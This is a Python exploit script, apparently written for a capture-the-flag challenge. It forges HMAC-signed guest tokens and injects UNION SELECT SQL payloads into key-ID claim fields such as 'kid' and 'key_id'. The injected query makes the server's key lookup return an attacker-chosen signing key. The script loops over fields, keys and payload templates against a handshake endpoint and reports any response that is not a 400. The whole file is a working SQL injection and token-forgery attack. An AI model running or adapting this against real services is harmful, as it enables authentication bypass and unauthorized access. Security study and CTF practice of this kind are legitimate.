#!/usr/bin/env python3
"""Multi-column UNION kid SQLi matrix + more selector field names."""
import sys, json, base64, hmac, hashlib, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import serialization

def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
def mkpub():
    priv = ec.generate_private_key(ec.SECP256R1())
    return base64.b64encode(priv.public_key().public_bytes(
        serialization.Encoding.X962, serialization.PublicFormat.UncompressedPoint)).decode()
def hs(tok):
    return gw.http_post_json("/api/transport/handshake", {"guest_token": tok, "client_pub": mkpub()})
def tok_of(claims, key):
    p = json.dumps(claims, separators=(",", ":")).encode()
    return b64u(p) + "." + b64u(hmac.new(key, p, hashlib.sha256).digest())

def main():
    now = int(time.time())
    n = 0
    for field in ["kid", "key_id", "keyid", "kid_header"]:
        for key in ["mykey42", "test"]:
            TPL = ["' UNION SELECT 1,'{K}' -- ", "' UNION SELECT '{K}','{K}' -- ",
                   "' UNION SELECT 'x','{K}' -- ", "' UNION SELECT NULL,'{K}' -- ",
                   "' UNION SELECT 1,2,'{K}' -- ", "' UNION SELECT 'a','b','{K}' -- "]
            for i, tm in enumerate(TPL):
                claims = {"typ": "guest", "sub": "guest-x", "iat": now}
                claims[field] = tm.format(K=key)
                t = tok_of(claims, key.encode())
                st, hd, b = hs(t)
                n += 1
                if st != 400:
                    print("HIT!!!", field, key, i, "=>", st, b[:200], flush=True)
                time.sleep(0.6)
            print("done", field, key, flush=True)
    print("DONE n", n, flush=True)

if __name__ == '__main__':
    main()
